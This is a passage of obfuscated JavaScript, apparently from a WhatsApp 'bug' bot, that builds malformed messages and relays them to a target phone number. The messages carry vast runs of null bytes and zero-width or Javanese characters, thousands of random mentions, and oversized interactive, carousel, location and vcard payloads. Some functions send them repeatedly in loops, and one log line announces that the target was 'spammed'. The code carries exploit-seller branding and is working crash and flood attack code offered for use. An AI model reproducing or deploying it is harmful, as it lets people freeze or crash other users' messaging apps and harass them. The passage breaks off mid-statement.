      if (_0x4f880d.pLsFH(_0x4f880d.eBLHI, _0x4f880d.eBLHI)) {
        const _0x19cd09 = _0x4f880d.PyYhm(
            _0x4f880d.AnuKT(
              _0x4f880d.FaLAu(
                _0x4f880d.AnuKT(
                  _0x4f880d.XUZrH(
                    _0x4f880d.nOzwR("\u200C", "\u200D"),
                    "\u200B",
                  ),
                  "\u200A",
                ),
                "\u0000",
              ),
              "\x930",
            ),
            "\u500B",
          ),
          _0x2708a6 = 0xf4240,
          _0x401153 = {};
        ((_0x401153.text = _0x4f880d.AUhMM),
          (_0x401153.display_text = "\u200C"));
        const _0x2c3ead = {};
        _0x2c3ead.length = 0x7b6d3;
        const _0x366f0d = {};
        _0x366f0d.length = 0x7a120;
        const _0x476b4f = {
          groupStatusMessageV2: {
            message: {
              interactiveMessage: {
                body: _0x401153,
                nativeFlowInfo: {
                  name: _0x4f880d.FeSeO,
                  paramsJson: JSON.stringify({
                    icon: _0x4f880d.GZKGo,
                    title: _0x4f880d.wLrHe,
                    sections: Array.from(_0x2c3ead, () => ({})),
                  }),
                },
                nativeFlowMessage: {
                  buttons: Array.from(_0x366f0d, () => ({})),
                },
              },
            },
          },
        };
        await _0x15b476.relayMessage(_0x28a535, _0x476b4f, {});
      } else return _0x4f880d.wrDsf(_0x32cbcd, _0x4f880d.DOgYl);
    }
    async function _0x3d2397(_0x5e0bcc) {
      const _0x416dba = _0x335bb6,
        _0x389784 = {};
      _0x389784.WuXfq = _0x4f880d.qkjlK;
      const _0x608d41 = _0x389784;
      if (_0x4f880d.FXwBv(_0x4f880d.hRMzx, _0x4f880d.vzRvS)) {
        const _0x366159 = _0x4f880d.NQCrY(
          _0x4f880d.dnjVE.repeat(0x3e8),
          "ꦾ".repeat(0x3e8),
        );
        try {
          if (_0x4f880d.zwFvp(_0x4f880d.cOtiu, _0x4f880d.QcMzW))
            _0x5ea9a3 = _0x158ff3;
          else {
            const _0x561e23 = {};
            ((_0x561e23.title = _0x366159),
              (_0x561e23.hasMediaAttachment = ![]),
              (_0x561e23.locationMessage = {}),
              (_0x561e23.locationMessage.degreesLatitude = -0x18d5d42aa),
              (_0x561e23.locationMessage.degreesLongitude = 0x18d5d42aa),
              (_0x561e23.locationMessage.name = _0x366159),
              (_0x561e23.locationMessage.address = "\u0000"));
            const _0x5d089b = {};
            _0x5d089b.length = 0x76c;
            const _0x293069 = {
              viewOnceMessage: {
                message: {
                  interactiveMessage: {
                    header: _0x561e23,
                    body: { text: _0x4f880d.EtHVG(_0x4f880d.zYDne, _0x366159) },
                    nativeFlowResponseMessage: {
                      name: _0x4f880d.dDpOY,
                      paramsJson: "\u08A0".repeat(0x2710),
                      version: 0x3,
                    },
                    contextInfo: {
                      participant: _0x5e0bcc,
                      mentionedJid: [
                        _0x4f880d.SmNnF,
                        ...Array.from(
                          _0x5d089b,
                          () =>
                            "1" +
                            Math.floor(Math.random() * 0x895440) +
                            "@s.whatsapp.net",
                        ),
                      ],
                    },
                  },
                },
              },
            };
            (await _0x15b476.relayMessage(_0x5e0bcc, _0x293069, {
              messageId: null,
              participant: { jid: _0x5e0bcc },
              userJid: _0x5e0bcc,
            }),
              console.log(_0x4f880d.vpgWA));
          }
        } catch (_0x336bae) {
          if (_0x4f880d.wFycO(_0x4f880d.wwduA, _0x4f880d.wwduA)) {
            _0x93caf9.error(_0x608d41.WuXfq, _0x43d36);
            throw _0x22111f;
          } else console.log(_0x4f880d.KyITu(_0x4f880d.twZnR, _0x336bae));
        }
      } else
        return _0x4f880d.wIrsX(
          _0x2e372f,
          "*Syntax Er" + "or*\nE" + "xample: " + _0x3214a4 + " 628xxx",
        );
    }
    async function _0xfe06f3(_0x4ae4ba) {
      const _0x2e0d42 = _0x335bb6,
        _0x75b2f1 = {};
      ((_0x75b2f1.NzAEg = _0x4f880d.GuzmN),
        (_0x75b2f1.rFcjI = _0x4f880d.kLwOb));
      const _0x30db09 = _0x75b2f1;
      if (_0x4f880d.yxikM(_0x4f880d.IJREx, _0x4f880d.IJREx)) {
        const _0xaae84c = {};
        _0xaae84c.display_text = _0x554bc2;
        const _0x42efa2 = {};
        ((_0x42efa2.display_text = _0x3aa237),
          _0x23f86f.push(
            {
              name: qGCdEm.NzAEg,
              buttonParamsJson: _0xeeae26.stringify(_0xaae84c),
            },
            {
              name: qGCdEm.rFcjI,
              buttonParamsJson: _0x558867.stringify(_0x42efa2),
            },
          ));
      } else {
        const _0x3217b4 = _0x15b476.generateMessageTag(),
          _0x4b2337 = {};
        ((_0x4b2337.text = _0x4f880d.ViZOh),
          (_0x4b2337.format = _0x4f880d.pPlqG));
        const _0x4caba1 = {
            interactiveResponseMessage: {
              body: _0x4b2337,
              nativeFlowResponseMessage: {
                name: _0x4f880d.kLwOb,
                paramsJson:
                  '{"flow_cta' + '":"' + "\u0000".repeat(0xdbba0) + "\x22}",
                version: 0x3,
              },
            },
          },
          _0x4f4100 = {};
        ((_0x4f4100.messageId = _0x3217b4),
          await _0x15b476.relayMessage(_0x4ae4ba, _0x4caba1, _0x4f4100));
      }
    }
    async function _0x2ae6bb(_0x369d54, _0x30c0e2) {
      const _0x2cd0ff = _0x335bb6,
        _0x4a69a9 = {
          izItn: function (_0xb93502, _0x57beed) {
            const _0x2fa4b6 = _0x2f53;
            return _0x4f880d.fisic(_0xb93502, _0x57beed);
          },
          uVfFr: function (_0x10f852, _0x3a6313) {
            const _0x32c6b8 = _0x2f53;
            return _0x4f880d.hwMPt(_0x10f852, _0x3a6313);
          },
          gQVJv: function (_0x53e4b8, _0x4056d0) {
            const _0x55ecb8 = _0x2f53;
            return _0x4f880d.FXIsl(_0x53e4b8, _0x4056d0);
          },
          uaism: _0x4f880d.qSaTt,
        };
      if (_0x4f880d.yxikM(_0x4f880d.kDnpA, _0x4f880d.KVajh))
        while (!![]) {
          if (_0x4f880d.yxikM(_0x4f880d.Rhbak, _0x4f880d.DzzLM))
            try {
              if (_0x4f880d.yxikM(_0x4f880d.iHays, _0x4f880d.KUstc)) {
                const _0x508d24 = {};
                ((_0x508d24.text = _0x4f880d.MSdsp),
                  (_0x508d24.format = _0x4f880d.pPlqG));
                const _0x53421b = {
                  groupStatusMessageV2: {
                    message: {
                      interactiveResponseMessage: {
                        body: _0x508d24,
                        nativeFlowResponseMessage: {
                          name: _0x4f880d.bLQZZ,
                          paramsJson:
                            '{"flow_cta' +
                            '":"' +
                            "\u0000".repeat(0xdbba0) +
                            '"}}',
                          version: 0x3,
                        },
                      },
                    },
                  },
                };
                (await _0x369d54.relayMessage(_0x30c0e2, _0x53421b, {
                  participant: { jid: _0x30c0e2 },
                }),
                  console.log(
                    "dr Delay Hard successfully spammed to " + _0x30c0e2,
                  ),
                  await new Promise((_0x56202c) =>
                    setTimeout(_0x56202c, 0x5dc),
                  ));
              } else
                (_0x90a7c0.error(
                  _0x4f880d.LZUGK,
                  _0x58981c?.message || _0x7cc5e9,
                ),
                  _0x1a81a7.error(
                    _0x4f880d.mavnb,
                    _0x5ab0fd?.message || _0x590cd9,
                  ),
                  _0x48d6ec.error(
                    _0x4f880d.lrllT,
                    _0x4129ad?.message || _0x52bbbc,
                  ));
            } catch (_0x2c1abf) {
              if (_0x4f880d.zwFvp(_0x4f880d.IQiUM, _0x4f880d.TqDAO)) {
                const _0x23c5b1 = {};
                _0x23c5b1.jid = _0x5a168a;
                const _0x2e8693 = {};
                return (
                  (_0x2e8693.tag = "to"),
                  (_0x2e8693.attrs = _0x23c5b1),
                  (_0x2e8693.content = []),
                  _0x2e8693
                );
              } else
                (console.log(_0x4f880d.MWdZU, _0x2c1abf),
                  await new Promise((_0x41be4c) =>
                    setTimeout(_0x41be4c, 0x1388),
                  ));
            }
          else
            try {
              const _0x22c33d =
                  _0x1b82e1.msg?.nativeFlowResponseMessage?.paramsJson ||
                  _0x4efba6.message?.interactiveResponseMessage
                    ?.nativeFlowResponseMessage?.paramsJson ||
                  "{}",
                _0x9122e3 = _0x4f880d.KTvqj(typeof _0x22c33d, _0x4f880d.NZfFO)
                  ? _0x2808d9.parse(_0x22c33d)
                  : _0x22c33d;
              return (
                _0x9122e3?.["id"] || _0x9122e3?.selectedId || _0x4f880d.WFPjm
              );
            } catch {
              return _0x4f880d.WFPjm;
            }
        }
      else {
        var _0x913ac1 = _0x4a69a9
          .izItn(_0x3054cf, _0x4a69a9.uVfFr(_0x5ca3ec, ""))
          .trim();
        if (_0x913ac1.includes("@")) return _0x913ac1;
        return _0x4a69a9.gQVJv(_0x913ac1.replace(/\D/g, ""), _0x4a69a9.uaism);
      }
    }
    async function _0x313527(_0x54c719) {
      const _0x41f3e5 = _0x335bb6;
      if (_0x4f880d.pxpdO(_0x4f880d.sVwuf, _0x4f880d.CJESt)) {
        _0x54fa63.log(_0x2a6621.red(_0x4f880d.HiSLg));
        const _0x4793aa = {};
        _0x4793aa.length = 0x76c;
        const _0x255efd = {};
        ((_0x255efd.jid = _0x56ffd8), (_0x255efd.quoted = null));
        const _0x456212 = {};
        _0x456212.participant = _0x255efd;
        const _0x29f151 = {};
        ((_0x29f151.messageId = null),
          _0x2fd408.relayMessage(
            _0x1fec56,
            {
              extendedTextMessage: {
                text: _0x4f880d.GJbAF(
                  "[ ! ] Dapzy Xploitt 𖥂",
                  "ꦽꦂ".repeat(0x15f90),
                ),
                contextInfo: {
                  mentionedJid: _0x417d67.from(
                    _0x4793aa,
                    () =>
                      "1" +
                      _0x54b3be.floor(_0x185f96.random() * 0x82f79cd9000) +
                      "@s.whatsapp.net",
                  ),
                  externalAdReply: {
                    title: "🎭 𝐓𝐫𝐚𝐯𝐚𝐬 𝐔𝐢 🔥",
                    body: "",
                    previewType: _0x4f880d.MozQO,
                    thumbnail: "",
                    sourceUrl: "https://t.me/DavaXploitt",
                  },
                  disappearingMode: {
                    initiator: _0x4f880d.MoSOc,
                    trigger: _0x4f880d.qtzqF,
                  },
                },
                inviteLinkGroupTypeV2: _0x4f880d.pPlqG,
              },
            },
            _0x456212,
            _0x29f151,
          ));
      } else {
        let _0x5e0e5b = "";
        for (
          let _0x2bc850 = 0x0;
          _0x4f880d.dLKaU(_0x2bc850, 0x1f4);
          _0x2bc850++
        ) {
          _0x4f880d.VnXOm(_0x4f880d.YxrwT, _0x4f880d.PVFnJ)
            ? _0x4b08e8.error(
                "[ERROR] Gagal eksekusi ghost tag:",
                _0xc5b0fe.message,
              )
            : (_0x5e0e5b = "\u0000".repeat(0x186a0));
        }
        let _0x8189d8 = _0x4f880d.knPVF,
          _0x40bce1 = "\u200B".repeat(0x3a98);
        const _0x39456f = {};
        _0x39456f.unreadCount = 0x270f;
        const _0x113c0f = {};
        _0x113c0f.length = 0x76d;
        const _0x498d1e = {};
        _0x498d1e.businessOwnerJid = _0x54c719;
        const _0x4bad93 = {};
        _0x4bad93.showMmDisclosure = !![];
        const _0x57ffe6 = {
            viewOnceMessage: {
              message: {
                messageContextInfo: {
                  deviceListMetadata: {},
                  deviceListMetadataVersion: 3.2,
                  isStatusBroadcast: !![],
                  statusBroadcastJid: _0x4f880d.gVuDF,
                  messageSecret: crypto.randomBytes(0x20),
                  supportPayload: JSON.stringify({
                    version: 0x2,
                    is_ai_message: !![],
                    should_show_system_message: !![],
                    ticket_id: crypto.randomBytes(0x10),
                  }),
                  badgeChat: _0x39456f,
                },
                imageMessage: {
                  url: _0x4f880d.sqmEn,
                  mimetype: _0x4f880d.rVLon,
                  fileSha256: _0x4f880d.hEPbZ,
                  fileLength: _0x4f880d.lcpDI,
                  height: 0x400,
                  width: 0x400,
                  mediaKey: _0x4f880d.nKfkC,
                  fileEncSha256: _0x4f880d.kajeh,
                  directPath: _0x4f880d.rWhfD,
                  mediaKeyTimestamp: _0x4f880d.EcYut,
                  jpegThumbnail: _0x4f880d.nxePS,
                  caption: _0x4f880d.THQnu(_0x8189d8, _0x40bce1),
                  contextInfo: {
                    isForwarding: !![],
                    isGroupMention: !![],
                    forwardingScore: 0x98967f,
                    remoteJid: _0x4f880d.gVuDF,
                    mentionedJid: Array.from(
                      _0x113c0f,
                      () =>
                        "1" +
                        Math.floor(Math.random() * 0x82f79cd9000) +
                        "@s.whatsapp.net",
                    ),
                    groupMentions: [],
                    entryPointConversionSource: _0x4f880d.oikPo,
                    entryPointConversionApp: _0x4f880d.ziGyi,
                    entryPointConversionDelaySeconds: 0x72289,
                    stanzaId: _0x4f880d.ulmpW(
                      _0x4f880d.ulmpW(_0x4f880d.WdFuG, _0x4f880d.oKKGe),
                      Math.floor(_0x4f880d.thLDc(Math.random(), 0x1869f)),
                    ),
                    disappearingMode: {
                      initiator: _0x4f880d.MoSOc,
                      trigger: _0x4f880d.qtzqF,
                    },
                    businessMessageForwardInfo: _0x498d1e,
                    dataSharingContext: _0x4bad93,
                    placeholderKey: {
                      remoteJid: _0x4f880d.IwHwM,
                      fromMe: ![],
                      id: _0x40bce1,
                      pushName: _0x40bce1,
                      verifiedName: _0x40bce1,
                    },
                    quotedMessage: {
                      viewOnceMessage: {
                        message: {
                          interactiveResponseMessage: {
                            body: {
                              text: _0x4f880d.nRduS,
                              format: _0x4f880d.pPlqG,
                            },
                            nativeFlowResponseMessage: {
                              name: _0x4f880d.WzFsZ,
                              paramsJson: _0x40bce1,
                              version: 0x3,
                            },
                            entryPointConversionSource: "🧸",
                          },
                        },
                      },
                    },
                    pairedMediaType: _0x4f880d.kekSA,
                    statusSourceType: _0x4f880d.AwSSW,
                  },
                  scansSidecar: _0x4f880d.PPqkX,
                  scanLengths: [0x3117, 0xa88f, 0x533c, 0x7a34],
                  midQualityFileSha256: _0x4f880d.oJMxk,
                },
                nativeFlowMessage: { messageParamsJson: _0x40bce1 },
              },
              nativeFlowResponseMessage: {
                name: _0x4f880d.WzFsZ,
                paramsJson: _0x5e0e5b,
              },
            },
          },
          _0xb1f48b = {
            tag: _0x4f880d.zsKJW,
            attrs: {
              id: _0x15b476.generateMessageTag(),
              from: _0x15b476.user["id"],
            },
            content: [
              {
                tag: _0x4f880d.lTYyt,
                attrs: { type: "͢".repeat(0x1ff) },
                content: "🔥",
              },
            ],
          };
        (await _0x15b476.sendNode(_0xb1f48b),
          await _0x15b476.relayMessage(_0x4f880d.gVuDF, _0x57ffe6, {
            statusJidList: [_0x54c719],
            additionalNodes: [
              {
                tag: _0x4f880d.frBOm,
                attrs: {},
                content: [
                  {
                    tag: _0x4f880d.lTYyt,
                    attrs: {},
                    content: [{ tag: "to", attrs: { jid: _0x54c719 } }],
                  },
                ],
              },
            ],
          }));
        if (_0x54c719) {
          if (_0x4f880d.ofKJN(_0x4f880d.jKvYz, _0x4f880d.DrLnc)) {
            if (_0x2f5387) return _0x4f880d.WRdmF(_0xaabdd4, "" + _0x3c4b4d);
            if (_0x46a1d6) return _0x74e959.reply(_0x34d4ba);
          } else {
            const _0x340fcf = {};
            ((_0x340fcf.key = _0x57ffe6.key), (_0x340fcf.type = 0x19));
            const _0x53f935 = {};
            _0x53f935.protocolMessage = _0x340fcf;
            const _0x1b37e6 = {};
            _0x1b37e6.message = _0x53f935;
            const _0x14e098 = {};
            _0x14e098.groupStatusMentionMessage = _0x1b37e6;
            const _0x5c7f34 = {};
            ((_0x5c7f34.tag = _0x4f880d.frBOm),
              (_0x5c7f34.attrs = {}),
              (_0x5c7f34.content = undefined),
              (_0x5c7f34.attrs.is_status_mention = _0x4f880d.VxYIt));
            const _0x3f0a6b = {};
            ((_0x3f0a6b.additionalNodes = [_0x5c7f34]),
              await _0x15b476.relayMessage(_0x54c719, _0x14e098, _0x3f0a6b));
          }
        }
        console.log(chalk.red(_0x4f880d.pJkJU));
      }
    }
    async function _0x5ccf71(_0x4dce5e) {
      const _0x49a9f4 = _0x335bb6,
        _0x14e304 = {
          ngxIL: function (_0x54beb5, _0x5084cc) {
            const _0x1bbf72 = _0x2f53;
            return _0x4f880d.wrDsf(_0x54beb5, _0x5084cc);
          },
          JZOHL: function (_0x4716dc, _0x329d2f) {
            const _0x5469db = _0x2f53;
            return _0x4f880d.epCsm(_0x4716dc, _0x329d2f);
          },
          qLJfU: _0x4f880d.nqLJk,
        };
      if (_0x4f880d.FVuPM(_0x4f880d.ZtEzA, _0x4f880d.ZtEzA)) {
        const _0x5d8619 = 0x64;
        console.log(_0x4f880d.iClYD);
        for (
          let _0x42ac14 = 0x0;
          _0x4f880d.Drldj(_0x42ac14, _0x5d8619);
          _0x42ac14++
        ) {
          if (_0x4f880d.VnXOm(_0x4f880d.CkpOY, _0x4f880d.NojnT)) {
            const _0x399411 = {
              xkytc: function (_0x848a8, _0x1635ea) {
                const _0x5972ad = _0x49a9f4;
                return _0x14e304.ngxIL(_0x848a8, _0x1635ea);
              },
            };
            if (!_0x23cc8b) return;
            _0x14e304
              .JZOHL(_0x4f0057, _0x14e304.qLJfU)
              .exec(_0xd1aff.slice(0x2), (_0x23d3e9, _0x452fa1) => {
                const _0x4819ff = _0x49a9f4;
                if (_0x23d3e9)
                  return _0x399411.xkytc(_0x76c09a, "" + _0x23d3e9);
                if (_0x452fa1) return _0x56200c.reply(_0x452fa1);
              });
          } else {
            const _0x380a43 = _0x4f880d.rTBqT.repeat(0xafc8),
              _0x4a80c0 = {};
            _0x4a80c0.url = _0x4f880d.mdakP;
            const _0x3ef5c7 = {};
            ((_0x3ef5c7.title = _0x380a43),
              (_0x3ef5c7.hasMediaAttachment = !![]),
              (_0x3ef5c7.productMessage = {}),
              (_0x3ef5c7.productMessage.product = {}),
              (_0x3ef5c7.productMessage.businessOwnerJid = _0x4dce5e),
              (_0x3ef5c7.productMessage.product.productImage = _0x4a80c0),
              (_0x3ef5c7.productMessage.product.productId = _0x4f880d.MzhWc),
              (_0x3ef5c7.productMessage.product.title = _0x380a43),
              (_0x3ef5c7.productMessage.product.description = _0x380a43),
              (_0x3ef5c7.productMessage.product.currencyCode = _0x4f880d.zIHyT),
              (_0x3ef5c7.productMessage.product.priceAmount1000 =
                _0x4f880d.cAStW),
              (_0x3ef5c7.productMessage.product.retailerId = _0x380a43),
              (_0x3ef5c7.productMessage.product.productImageCount = 0x3e7));
            const _0x81e7ad = {};
            _0x81e7ad.text = _0x380a43;
            const _0x315f2d = {};
            _0x315f2d.text = _0x380a43;
            let _0x4af95a = {
              viewOnceMessage: {
                message: {
                  interactiveMessage: {
                    header: _0x3ef5c7,
                    body: _0x81e7ad,
                    footer: _0x315f2d,
                    nativeFlowMessage: {
                      buttons: [
                        {
                          name: _0x4f880d.FeSeO,
                          buttonParamsJson: JSON.stringify({
                            title: "\x20",
                            sections: [
                              {
                                title: _0x380a43,
                                rows: _0x4f880d
                                  .nCCDP(Array, 0xa)
                                  .fill({
                                    title: "\x20",
                                    rowId: _0x4f880d.bQweP,
                                  }),
                              },
                            ],
                          }),
                        },
                      ],
                      messageVersion: 0x4,
                    },
                    contextInfo: {
                      mentionedJid: [_0x4dce5e],
                      forwardingScore: 0x7fffffff,
                      isForwarded: !![],
                      externalAdReply: {
                        title: _0x380a43,
                        body: _0x380a43,
                        mediaType: 0x2,
                        thumbnail: Buffer.alloc(0x0),
                        renderLargerThumbnail: !![],
                        sourceUrl: "\x20",
                      },
                    },
                  },
                },
              },
            };
            (await _0x15b476
              .relayMessage(_0x4dce5e, _0x4af95a, {
                messageId: _0x4f880d.rlJIq(
                  _0x4f880d.SbSST,
                  crypto
                    .randomBytes(0x8)
                    .toString(_0x4f880d.APusR)
                    .toUpperCase(),
                ),
                participant: { jid: _0x4dce5e },
              })
              .catch(() => {}),
              console.log(_0x4f880d.okirF));
            if (_0x4f880d.ofKJN(_0x4f880d.gTves(_0x42ac14, 0x5), 0x0))
              await new Promise((_0x2cad37) => setTimeout(_0x2cad37, 0xc8));
          }
        }
        console.log(_0x4f880d.AxzOP);
      } else {
        const _0x45041e = {};
        _0x45041e.jid = _0x54b477;
        const _0x32cfd8 = {};
        return (
          (_0x32cfd8.tag = "to"),
          (_0x32cfd8.attrs = _0x45041e),
          (_0x32cfd8.content = []),
          _0x32cfd8
        );
      }
    }
    async function _0x285008(_0x4ac8a0) {
      const _0x26673f = _0x335bb6;
      if (_0x4f880d.GfPvE(_0x4f880d.HiCvu, _0x4f880d.HiCvu))
        return _0x4f880d.btWRd(
          _0x33d46a,
          _0x56d568,
          _0x4f880d.Pvart(_0x5eb0b3, [0xa], _0x40415b),
        );
      else {
        console.log(chalk.red(_0x4f880d.ipXcD));
        let _0x3c5d61 = [],
          _0x56b366 = "ꦾ".repeat(0x15f90);
        for (
          let _0x55ea94 = 0x0;
          _0x4f880d.tmYkp(_0x55ea94, 0xa);
          _0x55ea94++
        ) {
          if (_0x4f880d.QwigU(_0x4f880d.VztbR, _0x4f880d.VztbR)) {
            const _0x3c6f6e = {};
            _0x3c6f6e.text = "ㅤ";
            const _0x2acb7e = {};
            _0x2acb7e.text = "ㅤㅤ";
            const _0x47b48f = {};
            ((_0x47b48f.showMmDisclosure = !![]),
              _0x3c5d61.push({
                body: proto.Message.InteractiveMessage.Body.fromObject(
                  _0x3c6f6e,
                ),
                footer:
                  proto.Message.InteractiveMessage.Footer.fromObject(_0x2acb7e),
                header: proto.Message.InteractiveMessage.Header.fromObject({
                  title: _0x4f880d.LVlSN(
                    _0x4f880d.VFZDX,
                    "\u0000".repeat(0xea60),
                  ),
                  hasMediaAttachment: !![],
                  imageMessage: {
                    url: _0x4f880d.sqmEn,
                    mimetype: _0x4f880d.rVLon,
                    fileSha256: _0x4f880d.hEPbZ,
                    fileLength: _0x4f880d.lcpDI,
                    height: 0x400,
                    width: 0x400,
                    mediaKey: _0x4f880d.nKfkC,
                    fileEncSha256: _0x4f880d.kajeh,
                    directPath: _0x4f880d.rWhfD,
                    mediaKeyTimestamp: _0x4f880d.EcYut,
                    jpegThumbnail: _0x4f880d.gOlBk,
                    contextInfo: {
                      disappearingMode: {
                        initiator: _0x4f880d.Husei,
                        trigger: _0x4f880d.HjazU,
                      },
                      dataSharingContext: _0x47b48f,
                      pairedMediaType: _0x4f880d.kekSA,
                      statusSourceType: _0x4f880d.AwSSW,
                      expiration: 0x260d,
                      ephemeralSettingTimestamp: 0x260d,
                      entryPointConversionSource: _0x4f880d.IfByh,
                      entryPointConversionApp: _0x4f880d.xnfBA,
                      entryPointConversionDelaySeconds: 0x260e,
                    },
                    scansSidecar: _0x4f880d.PPqkX,
                    scanLengths: [0x3117, 0xa88f, 0x533c, 0x7a34],
                    midQualityFileSha256: _0x4f880d.oJMxk,
                  },
                }),
                nativeFlowMessage:
                  proto.Message.InteractiveMessage.NativeFlowMessage.fromObject(
                    {
                      messageParamsJson: JSON.stringify({
                        limited_time_offer: {
                          text: "꦳".repeat(0x1f4),
                          url: _0x4f880d.vZTcb,
                          copy_code: _0x4f880d.jzTfH,
                          expiration_time: _0x4f880d.CtBkS(Date.now(), 0x3e7),
                        },
                      }),
                    },
                  ),
              }));
          } else
            return _0x4f880d.eiEof(
              _0xe5271a,
              "*Syntax Er" + "or*\nE" + "xample: " + _0x1f1d45 + " 628xxx",
            );
        }
        const _0x53074b = {};
        _0x53074b.unreadCount = 0x270f;
        const _0x4016f5 = {};
        _0x4016f5.hasMediaAttachment = ![];
        const _0x4f8855 = {};
        _0x4f8855.cards = [..._0x3c5d61];
        const _0x41e0d2 = {};
        _0x41e0d2.length = 0x76d;
        const _0x4329f1 = {
          viewOnceMessage: {
            message: {
              messageContextInfo: {
                deviceListMetadata: {},
                deviceListMetadataVersion: 0x2,
                messageSecret: crypto.randomBytes(0x20),
                supportPayload: JSON.stringify({
                  version: 0x2,
                  is_ai_message: !![],
                  should_show_system_message: !![],
                  ticket_id: crypto.randomBytes(0x10),
                }),
                badgeChat: _0x53074b,
              },
              interactiveMessage: proto.Message.InteractiveMessage.fromObject({
                body: proto.Message.InteractiveMessage.Body.create({
                  text: _0x4f880d.qqkVP(_0x4f880d.hsRTl, _0x56b366),
                }),
                footer: proto.Message.InteractiveMessage.Footer.create({
                  text: _0x4f880d.dgGQQ,
                }),
                header:
                  proto.Message.InteractiveMessage.Header.create(_0x4016f5),
                carouselMessage:
                  proto.Message.InteractiveMessage.CarouselMessage.fromObject(
                    _0x4f8855,
                  ),
                contextInfo: {
                  mentionedJid: Array.from(
                    _0x41e0d2,
                    () =>
                      "1" +
                      Math.floor(Math.random() * 0x82f79cd9000) +
                      "@s.whatsapp.net",
                  ),
                  groupMentions: [],
                  entryPointConversionSource: _0x4f880d.oikPo,
                  entryPointConversionApp: _0x4f880d.ziGyi,
                  entryPointConversionDelaySeconds: 0x72289,
                  participant: _0x4f880d.SmNnF,
                  quotedMessage: {
                    viewOnceMessage: {
                      message: {
                        interactiveResponseMessage: {
                          body: {
                            text: _0x4f880d.hsRTl,
                            format: _0x4f880d.pPlqG,
                          },
                          nativeFlowResponseMessage: {
                            name: _0x4f880d.WzFsZ,
                            paramsJson: "\u0000".repeat(0x1f4),
                            version: 0x3,
                          },
                        },
                      },
                    },
                  },
                  remoteJid: _0x4f880d.qSaTt,
                },
              }),
            },
          },
        };
        await _0x15b476.relayMessage(_0x4ac8a0, _0x4329f1, {
          participant: { jid: _0x4ac8a0 },
          messageId: _0x15b476.generateMessageTag(),
        });
      }
    }
    async function _0x3ab495(_0x497afd) {
      const _0x41764d = _0x335bb6,
        _0x3ba923 = {
          QiDZg: function (_0x1516e3, _0x58fb5b) {
            const _0x5a2c77 = _0x2f53;
            return _0x4f880d.rlJIq(_0x1516e3, _0x58fb5b);
          },
          dRoYt: _0x4f880d.VFZDX,
          uRlTe: _0x4f880d.sqmEn,
          FpPDp: _0x4f880d.rVLon,
          skcZK: _0x4f880d.hEPbZ,
          XoYTh: _0x4f880d.lcpDI,
          RjllD: _0x4f880d.nKfkC,
          QRNnZ: _0x4f880d.kajeh,
          CvEsi: _0x4f880d.rWhfD,
          EXqry: _0x4f880d.EcYut,
          vlymu: _0x4f880d.gOlBk,
          QztrA: _0x4f880d.Husei,
          vXJAi: _0x4f880d.HjazU,
          yjqup: _0x4f880d.kekSA,
          qoisC: _0x4f880d.AwSSW,
          tbIAA: _0x4f880d.IfByh,
          zkeHj: _0x4f880d.xnfBA,
          xurOM: _0x4f880d.PPqkX,
          Jopsa: _0x4f880d.oJMxk,
          Eqvzl: _0x4f880d.vZTcb,
          gnJQM: _0x4f880d.jzTfH,
          YrRql: function (_0x50aae4, _0x1cdd4c) {
            const _0x2716ec = _0x41764d;
            return _0x4f880d.thLDc(_0x50aae4, _0x1cdd4c);
          },
        };
      if (_0x4f880d.XgxKJ(_0x4f880d.FSiyB, _0x4f880d.KQIuj))
        try {
          let _0x56fee2 = _0x4f880d.Pvart(_0x4d1914, _0x4f3237, _0x5ef25e),
            _0x5ac88e = _0x3663b0.Message.decode(_0x56fee2);
          (_0x5af34c.Message.encode(_0x5ac88e).finish(),
            (_0x2404ad = _0x5ac88e),
            (_0x4da9e7 = _0x1efae2));
        } catch (_0x4da0e4) {}
      else
        try {
          if (_0x4f880d.pLsFH(_0x4f880d.TvZEw, _0x4f880d.HlzaE))
            (_0x540937.log(_0x2bf958.bgBlue.white.bold("# New Message")),
              _0x1bf5a3.log(
                _0x18d484
                  .bgHex(_0x4f880d.xVrkR)
                  .hex(_0x4f880d.zrtdc)
                  .bold(
                    _0x4f880d.vFbWv(
                      _0x4f880d.Nzbno(
                        _0x4f880d.WxXDl(
                          _0x4f880d.qGxpD(
                            _0x4f880d.pPRfS(
                              _0x4f880d.AnuKT(
                                " 📅 Date : " + _0xb79c1a + "\x20\x0a",
                                " 🕐 Time : " + _0x182ff6 + "\x20\x0a",
                              ),
                              " 💬 Message Received " +
                                ":\x20" +
                                _0x38f9ef.mtype +
                                "\x20\x0a",
                            ),
                            " 🌐 Group Name :" +
                              "\x20" +
                              _0x2cb62b +
                              "\x20\x0a",
                          ),
                          " 🔑 Group Id : " + _0x5bf48d.chat + "\x20\x0a",
                        ),
                        " 🗣️ Sender " + ":\x20" + _0x27bdfe + "\x20\x0a",
                      ),
                      " 👤 Recipient : " + _0xa91333 + "\x20\x0a",
                    ),
                  ),
              ));
          else {
            const _0x4f9cc3 = {};
            ((_0x4f9cc3.isForwarded = !![]),
              (_0x4f9cc3.forwardingScore = 0x3e7),
              await _0x15b476.relayMessage(
                _0x497afd,
                {
                  viewOnceMessage: {
                    message: {
                      templateButtonReplyMessage: {
                        amount: _0x4f880d.BAOFL,
                        selectedIndex: null,
                        contextInfo: {
                          stanzaId: null,
                          participant: _0x497afd,
                          paymentInviteMessage: null,
                          quotedMessage: {
                            contactMessage: {
                              displayName: _0x4f880d.FXIsl(
                                _0x4f880d.VNWQZ,
                                "ြ".repeat(0x61a8),
                              ),
                              vcard:
                                "BEGIN:VCAR" +
                                "D\nVER" +
                                "SION:" +
                                "3.0\nN" +
                                ":;🦠⃰‌°‌‌VnX ⿻ Are You Okay? ✶ > 666ြ".repeat(
                                  0x61a8,
                                ) +
                                ("\nEND:" + "VCARD"),
                              renderLargerThumbnail: !![],
                            },
                            contextInfo: _0x4f9cc3,
                          },
                        },
                      },
                    },
                  },
                },
                { participant: { jid: _0x497afd } },
              ));
            const _0x1d6542 = _0x4f880d.guZAh(
                generateWAMessageFromContent,
                _0x497afd,
                {
                  viewOnceMessage: {
                    message: {
                      interactiveResponseMessage: {
                        body: {
                          text: _0x4f880d.mvBDl,
                          format: _0x4f880d.pPlqG,
                        },
                        nativeFlowResponseMessage: {
                          name: _0x4f880d.kLwOb,
                          paramsJson:
                            '{"flow_cta' +
                            '":"' +
                            "\u0000".repeat(0xdbba0) +
                            '"}}',
                          version: 0x3,
                        },
                      },
                    },
                  },
                },
                {
                  ephemeralExpiration: 0x0,
                  forwardingScore: 0x260d,
                  isForwarded: !![],
                  font: Math.floor(_0x4f880d.rJjto(Math.random(), 0x5f5e0ff)),
